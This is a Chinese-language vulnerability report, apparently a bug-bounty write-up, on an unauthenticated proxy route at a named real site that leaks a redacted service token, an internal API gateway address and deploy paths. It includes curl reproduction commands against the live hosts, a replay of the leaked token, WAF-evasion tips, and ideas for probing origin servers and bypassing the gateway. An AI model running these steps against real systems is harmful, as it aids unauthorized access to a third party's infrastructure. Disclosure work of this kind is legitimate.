# getsetup webapi.getsetup.io /api/instructors —— 未授权异常透传泄露下游 Token 与内部 API 网关

## 1. 结论

`https://webapi.getsetup.io/api/instructors` 是一个 Node.js + axios 写的**下游代理路由**。
它在把请求转发给上游时，上游返回 403；代理层未捕获该 axios 错误，直接把
**axios 的完整 `config` 对象 + Node.js 异常栈**当作业务响应返回，HTTP 状态 422。

因为是异常透传，**未授权访问与带合法会员 JWT 访问得到的响应逐字节相同**。

泄露内容：

| 字段 | 值 |
|---|---|
| 下游 URL | `https://api.getsetup.io/api/v1/instructors/` |
| 下游凭据 | `Authorization: Token <REDACTED>`（40 位 hex，DRF Token 形态，硬编码在服务端） |
| 客户端库 | `axios/0.19.2` |
| 部署路径 | `/opt/app/node_modules/axios/lib/core/createError.js` |
| 上游失败状态 | `Request failed with status code 403` |

上游 `api.getsetup.io` 前置为 **AWS API Gateway**（SigV4/IAM 校验）：
无认证 → `403 / 42B {"message":"Missing Authentication Token"}`；
带该 DRF Token → `403 / 176B {"message":"Invalid key=value pair (missing equal-sign) in Authorization header ..."}`。
即该 Token **当前不可直接复用**，本条影响面为「凭据 + 内部基础设施泄露」，未取得业务数据。

## 2. 前置条件

- HTTPS 可达 `webapi.getsetup.io`；
- **无需**账号 / Cookie / Authorization 头；
- 本机有 TUN / fake-IP / 全局代理时加 `--noproxy '*'`（否则可能被本地代理改写或打空）。

## 3. 复现

### 3.1 未授权取异常回显

```bash
curl.exe -sk --noproxy '*' --compressed -D hdr.txt -o body.json \
  https://webapi.getsetup.io/api/instructors
```

期望结果（HTTP 422，body ≈ 1009 字节）：

```json
{
  "message": "ERROR",
  "error": {
    "message": "Request failed with status code 403",
    "name": "Error",
    "stack": "Error: Request failed with status code 403\n    at createError (/opt/app/node_modules/axios/lib/core/createError.js:16:15) ...",
    "config": {
      "url": "https://api.getsetup.io/api/v1/instructors/",
      "method": "get",
      "headers": {
        "Accept": "application/json, text/plain, */*",
        "Authorization": "Token <REDACTED>",
        "User-Agent": "axios/0.19.2"
      },
      "transformRequest": [null],
      "transformResponse": [null],
      "timeout": 0,
      "xsrfCookieName": "XSRF-TOKEN",
      "xsrfHeaderName": "X-XSRF-TOKEN",
      "maxContentLength": -1
    }
  }
}
```

### 3.2 对照：确认是异常透传而非鉴权回显

用任意合法 MEMBER JWT 请求同一 URL，响应逐字节相同（本实例同为 422 / 1009B）。
若两者不同，说明你打到的可能是别的中间层，需要重新定位路由。

### 3.3 上游核验（只发两发，不做字典）

```bash
# a) 无认证基线
curl.exe -sk --noproxy '*' -w '\n%{http_code}\n' \
  https://api.getsetup.io/api/v1/instructors/
# → 403 / 42B {"message":"Missing Authentication Token"}   ⇒ AWS API Gateway

# b) 带泄露的 Token
curl.exe -sk --noproxy '*' -H 'Authorization: Token <REDACTED>' -w '\n%{http_code}\n' \
  https://api.getsetup.io/api/v1/instructors/
# → 403 / 176B {"message":"Invalid key=value pair (missing equal-sign) in Authorization header ..."}
```

`Invalid key=value pair ... hashed with SHA-256 and encoded with Base64` 这类消息是
AWS API Gateway 拒绝非 SigV4 `Authorization` 头的标准回显 —— 说明 DRF Token 根本到不了后端 Django。

## 4. 判据

三条同时成立才算命中：

1. 未授权 GET 返回 JSON（本例 422），**不是**统一错误页、WAF 页或纯 404；
2. 响应体出现 axios `config`（含 `url` / `method` / `headers`）或 Node 栈帧（`createError.js`、`node_modules` 路径）；
3. 与带有效凭据的请求对比，`stack` / `config` 一致 → 排除「正常业务校验回显」。

## 5. 失败原因排查

- **路径猜错**：本实例是 `/api/instructors`，不是 `/api/v1/instructors`。先从 `www.getsetup.io` 前端 JS 里 grep 出真实代理前缀；
- **上游已修复**：若上游改返回 200，或代理层加了统一 error handler，回显就消失，本条失效；
- **本地代理污染**：`--noproxy '*'`，并用 `-D hdr.txt` 看真实响应头与状态码；
- **CDN/WAF 拦截**：换 `User-Agent: axios/0.19.2` 或浏览器 UA 重试；仍被拦就找别的未捕获异常点；
- **误判为「没打进去」**：本条价值在 `config`/`stack` 里的凭据与内部地址，不在返回的业务数据上。403/422 本身就是命中。

## 6. 后续方向（本条未验证）

- 用拿到的内部 API 域名做 stage / 路由探测：`/api/v1/`、`/prod`、`/stage`、`/dev`；
- 寻找绕过 API Gateway 直连的 Django 源站：同网段开放 8000/8080，或内网主机名；
- 该 Token 换鉴权位置（`X-Api-Key`、`Authorization: Bearer`）在**非网关入口**上重试；每个域名最多 2 发。

## 7. 影响面

- 泄露：内部 API 网关地址 + 版本路径、服务端硬编码的下游服务令牌、axios 精确版本（便于匹配已知 CVE / SSRF 行为）、容器内绝对部署路径 `/opt/app`；
- 未获得：任何用户数据（上游 Token 被网关挡下）；
- 严重度：medium。